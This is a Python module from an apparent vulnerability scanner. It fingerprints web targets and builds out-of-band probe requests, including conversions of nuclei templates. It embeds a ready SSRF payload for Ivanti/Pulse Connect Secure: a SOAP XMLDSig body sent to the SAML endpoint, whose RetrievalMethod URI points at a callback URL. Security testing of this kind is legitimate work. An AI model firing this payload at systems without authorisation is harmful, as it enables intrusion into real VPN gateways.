"""Protocol/product seed plans for hidden endpoints and raw XML/SOAP carriers.

Discovery-driven scanning cannot see endpoints that are neither linked from the
frontend nor present in JS/OpenAPI (for example SAML SOAP bindings).  This module
adds a small, extensible seed layer:

* Built-in product protocol profiles (fingerprint -> known public protocol surface).
  These are product/protocol facts, not CVE instructions.
* A user-supplied JSON/YAML seed file with the same schema, for PoCs/HAR-derived
  raw HTTP requests.
* Raw request templates use ``{url}`` as the canary slot and may be XML, SOAP,
  form, JSON, or any other textual body.  The orchestrator substitutes the
  per-probe canary URL and later validates callbacks with the normal triage.

Seed schema (YAML/JSON)::

    profiles:
      - id: my-hidden-endpoint
        match:
          title_regex: "Product Name"
          header_regex: "X-Powered-By: Foo"
          body_regex: "foo"
          host_regex: "example\\.com$"
        requests:
          - method: POST
            path: /internal/fetch
            content_type: text/xml
            headers: {X-Test: "1"}
            body: "<root><uri>{url}</uri></root>"
"""

from __future__ import annotations

import json
import re
from pathlib import Path
from typing import Any, Callable
from urllib.parse import urlsplit

import httpx

from .models import CarrierPlan, InjectPoint, Profile, StepPlan

_SEED_SAML_BODY = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>'
    '<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#"><ds:SignedInfo>'
    '<ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>'
    '<ds:SignatureMethod Algorithm="http://www.w3.org/2000/09/xmldsig#rsa-sha1"/>'
    "</ds:SignedInfo><ds:SignatureValue>qwerty</ds:SignatureValue>"
    '<ds:KeyInfo xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
    'xsi:schemaLocation="http://www.w3.org/2000/09/xmldsig" '
    'xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'
    '<ds:RetrievalMethod URI="{url}"/><ds:X509Data/></ds:KeyInfo>'
    "<ds:Object></ds:Object></ds:Signature></soap:Body></soap:Envelope>"
)

BUILTIN_PROFILES: list[dict[str, Any]] = [
    {
        "id": "ivanti-saml-retrieval-ssrf",
        "description": (
            "Ivanti/Pulse Connect Secure SAML SOAP binding accepts a remote "
            "XMLDSig RetrievalMethod URI (protocol surface; no CVE id required)."
        ),
        "match": {"title_regex": r"Pulse Connect Secure|Ivanti Connect Secure|Ivanti Policy Secure"},
        "requests": [
            {
                "method": "POST",
                "path": "/dana-ws/saml20.ws",
                "content_type": "text/xml",
                "headers": {"Accept": "*/*"},
                "body": _SEED_SAML_BODY,
            }
        ],
    }
]

_TITLE_RE = re.compile(r"<title[^>]*>(.*?)</title>", re.I | re.S)


def _load_seed_file(path: str | Path) -> list[dict[str, Any]]:
    p = Path(path)
    raw = p.read_bytes()
    if len(raw) > 512 * 1024:
        raise ValueError("seed file exceeds 512 KiB limit")
    text = raw.decode("utf-8", errors="replace")
    data: Any
    if p.suffix.lower() in {".yaml", ".yml"}:
        import yaml  # PyYAML is already used by the OpenAPI spec loader

        data = yaml.safe_load(text)
    else:
        data = json.loads(text)
    if isinstance(data, dict):
        data = data.get("profiles", [data])
    if not isinstance(data, list):
        raise ValueError("seed file must contain a list of profiles or a 'profiles' list")
    return [item for item in data if isinstance(item, dict)]


_NUCLEI_CANARY_RE = re.compile(r"\{\{\s*(?:interactsh-url|interactsh_url|oast-url|oast_url)\s*\}\}", re.I)
_NUCLEI_CANARY_URL_RE = re.compile(
    r"https?://\{\{\s*(?:interactsh-url|interactsh_url|oast-url|oast_url)\s*\}\}", re.I
)


def _sub_canary(value: str) -> str:
    # ``http://{{interactsh-url}}`` must become a single full canary URL, not
    # ``http://http://...``. Bare placeholders are also replaced for templates
    # that expect a URL value in their header/path.
    value = _NUCLEI_CANARY_URL_RE.sub("{url}", value)
    return _NUCLEI_CANARY_RE.sub("{url}", value)


def load_nuclei_seed_profiles(path: str | Path) -> tuple[list[dict[str, Any]], list[str]]:
    """Convert a nuclei HTTP template with raw requests into seed profiles.

    Supported: single/multiple ``http[].raw`` request blocks, ``{{interactsh-url}}``
    (or oast alias) as the canary slot, simple ``METHOD /path`` request lines.
    Nuclei matchers/extractors are ignored: the verification oracle is our own
    OOB callback, which is stronger than a template body matcher.
    """
    import yaml

    warnings: list[str] = []
    p = Path(path)
    try:
        raw_bytes = p.read_bytes()
        if len(raw_bytes) > 512 * 1024:
            return [], [f"nuclei template {str(path)!r} exceeds 512 KiB limit"]
        data = yaml.safe_load(raw_bytes.decode("utf-8", errors="replace"))
    except Exception as exc:
        return [], [f"nuclei template {str(path)!r} failed to load: {exc}"]
    if not isinstance(data, dict):
        return [], [f"nuclei template {str(path)!r} is not a mapping"]
    tid = str(data.get("id") or p.stem)
    info = data.get("info") if isinstance(data.get("info"), dict) else {}
    http_blocks = data.get("http")
    if not isinstance(http_blocks, list):
        return [], [f"nuclei template {tid!r}: no http block"]
    requests: list[dict[str, Any]] = []
    for block in http_blocks:
        if not isinstance(block, dict):
            continue
        raws = block.get("raw")
        if not isinstance(raws, list):
            continue
        for raw in raws:
            if not isinstance(raw, str):
                continue
            text = raw.replace("\r\n", "\n").lstrip("\n")
            head, _, body = text.partition("\n\n")
            lines = head.split("\n")
            if not lines:
                continue
            req_line = lines[0].strip().split()
            if len(req_line) < 2:
                warnings.append(f"nuclei template {tid!r}: unsupported request line")
                continue
            method, raw_path = req_line[0].upper(), req_line[1]
            if method not in {"GET", "POST", "PUT", "PATCH", "DELETE"}:
                warnings.append(f"nuclei template {tid!r}: unsupported method {method}")
                continue
            # Replace template host/base placeholders with a root-relative path.
            raw_path = re.sub(r"^\{\{\s*(?:Hostname|BaseURL|RootURL)\s*\}\}", "", raw_path, flags=re.I)
            if not raw_path.startswith("/"):
                raw_path = "/" + raw_path.split("://", 1)[-1].split("/", 1)[-1]
            if not _NUCLEI_CANARY_RE.search(body) and not _NUCLEI_CANARY_RE.search(raw_path):
                warnings.append(
                    f"nuclei template {tid!r}: no interactsh-url/oast placeholder; request skipped"
                )
                continue
            body = _sub_canary(body)
            raw_path = _sub_canary(raw_path)
            headers: dict[str, str] = {}
            content_type = ""
            for line in lines[1:]:
                if ":" not in line:
                    continue
                k, v = line.split(":", 1)
                k, v = k.strip(), v.strip()
                if not k or k.lower() in {"host", "content-length", "connection"}:
                    continue
                v = _sub_canary(v)
                if k.lower() == "content-type":
                    content_type = v
                else:
                    headers[k] = v
            # GET/HEAD bodies are not typical; empty body has no canary slot.
            if not _NUCLEI_CANARY_RE.search(body) and "{url}" not in body and "{url}" not in raw_path and not any("{url}" in v for v in headers.values()):
                warnings.append(f"nuclei template {tid!r}: canary slot missing after parsing")
                continue
            requests.append(
                {
                    "method": method,
                    "path": raw_path,
                    "content_type": content_type or "text/plain",
                    "headers": headers,
                    "body": body,
                }
            )
    if not requests:
        return [], warnings + [f"nuclei template {tid!r}: no usable raw requests"]
    profile = {
        "id": f"nuclei-{tid}",
        "description": str(info.get("name") or f"nuclei template {tid}"),
        "match": {"always": True},
        "requests": requests,
    }
    return [profile], warnings


def _title_of(html: str) -> str:
    m = _TITLE_RE.search(html or "")
    return re.sub(r"\s+", " ", m.group(1)).strip() if m else ""


def _profile_matches(
    profile: dict[str, Any], *, base_url: str, title: str, headers_text: str, body: str
) -> bool:
    match = profile.get("match") if isinstance(profile.get("match"), dict) else {}
    if match.get("always"):
        return True
    checks: list[bool] = []
    host = (urlsplit(base_url).hostname or "").lower()
    for key, text in (
        ("title_regex", title),
        ("header_regex", headers_text),
        ("body_regex", body),
        ("host_regex", host),
    ):
        pat = match.get(key)
        if pat:
            try:
                checks.append(bool(re.search(str(pat), text, re.I | re.S)))
            except re.error:
                checks.append(False)
    return bool(checks) and all(checks)


def _plan_from_request(
    profile: dict[str, Any], req: dict[str, Any]
) -> tuple[CarrierPlan | None, str]:
    method = str(req.get("method") or "POST").strip().upper()
    path = str(req.get("path") or "").strip()
    body = req.get("body")
    if method not in {"GET", "POST", "PUT", "PATCH", "DELETE"}:
        return None, f"unsupported method {method!r}"
    if not path.startswith("/") or path.startswith("//"):
        return None, f"non-relative/unsafe path {path!r}"
    if not isinstance(body, str) or "{url}" not in body:
        return None, "raw seed body must be a string containing {url}"
    if len(body) > 256 * 1024:
        return None, "raw seed body exceeds 256KB"
    headers: dict[str, str] = {}
    for k, v in (req.get("headers") or {}).items():
        ks, vs = str(k).strip(), str(v)
        if not ks or any(ch in ks for ch in "\r\n:") or any(ch in vs for ch in "\r\n"):
            return None, f"unsafe header {ks!r}"
        headers[ks] = vs
    content_type = str(req.get("content_type") or "").strip() or None
    if content_type and not any(k.lower() == "content-type" for k in headers):
        headers["Content-Type"] = content_type
    pid = str(profile.get("id") or "seed")
    reason = str(
        profile.get("description")
        or "protocol/product seed from built-in profile or user seed file"
    )
    plan = CarrierPlan(
        title=f"[seed] {pid} {method} {path}",
        endpoint_id=f"SEED:{pid}:{method} {path}",
        reason=f"协议/产品种子命中：{reason}",
        confidence=0.88,
        source="seed",
        steps=[
            StepPlan(
                name="seed",
                method=method,
                path=path,
                headers=headers,
                content_type=content_type,
                body=body,
            )
        ],
        inject=InjectPoint(
            step_index=0, location="raw", path="", carrier="direct_url", template="{url}"
        ),
        profile=Profile(kind="text"),
    )
    return plan, ""


def select_seed_plans(
    profiles: list[dict[str, Any]],
    *,
    base_url: str,
    title: str,
    headers_text: str,
    body: str,
) -> tuple[list[CarrierPlan], list[str], list[str]]:
    plans: list[CarrierPlan] = []
    warnings: list[str] = []
    matched: list[str] = []
    for profile in profiles:
        if not _profile_matches(
            profile, base_url=base_url, title=title, headers_text=headers_text, body=body
        ):
            continue
        pid = str(profile.get("id") or "seed")
        matched.append(pid)
        requests = profile.get("requests")
        if not isinstance(requests, list):
            warnings.append(f"seed profile {pid!r} has no requests list; skipped")
            continue
        for req in requests:
            if not isinstance(req, dict):
                continue
            plan, problem = _plan_from_request(profile, req)
            if plan is None:
                warnings.append(f"seed profile {pid!r}: {problem}; request skipped")
                continue
            plans.append(plan)
    return plans, warnings, matched


def discover_seed_plans(
    base_url: str,
    *,
    seed_file: str | Path | None = None,
    nuclei_templates: list[str] | None = None,
    use_builtin: bool = True,
    headers: dict[str, str] | None = None,
    timeout: float = 12.0,
    insecure_tls: bool = False,
    trust_env: bool = False,
    progress: Callable[[str], None] | None = None,
) -> tuple[list[CarrierPlan], list[str], dict[str, Any]]:
    """Fingerprint the landing page and build raw seed plans for matched profiles."""
    warnings: list[str] = []
    profiles: list[dict[str, Any]] = list(BUILTIN_PROFILES) if use_builtin else []
    if seed_file:
        try:
            profiles.extend(_load_seed_file(seed_file))
        except Exception as exc:
            warnings.append(f"seed file {str(seed_file)!r} failed to load: {exc}")
    for tpl_path in nuclei_templates or []:
        tpl_profiles, tpl_warnings = load_nuclei_seed_profiles(tpl_path)
        profiles.extend(tpl_profiles)
        warnings.extend(tpl_warnings)
    try:
        with httpx.Client(
            timeout=httpx.Timeout(timeout, connect=min(timeout, 8.0)),
            verify=not insecure_tls,
            follow_redirects=True,
            trust_env=trust_env,
            headers=headers or {},
        ) as client:
            resp = client.get(base_url.rstrip("/") + "/")
            html = resp.text or ""
            headers_text = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
    except Exception as exc:
        return [], warnings + [f"seed fingerprint fetch failed: {exc}"], {"matched": []}
    title = _title_of(html)
    plans, more_warnings, matched = select_seed_plans(
        profiles,
        base_url=base_url,
        title=title,
        headers_text=headers_text,
        body=html,
    )
    warnings.extend(more_warnings)
    if progress:
        try:
            progress(
                f"[seed] fingerprint title={title[:60]!r} matched={matched or '-'} seed_plans={len(plans)}"
            )
        except Exception:
            pass
    return plans, warnings, {"title": title, "matched": matched}
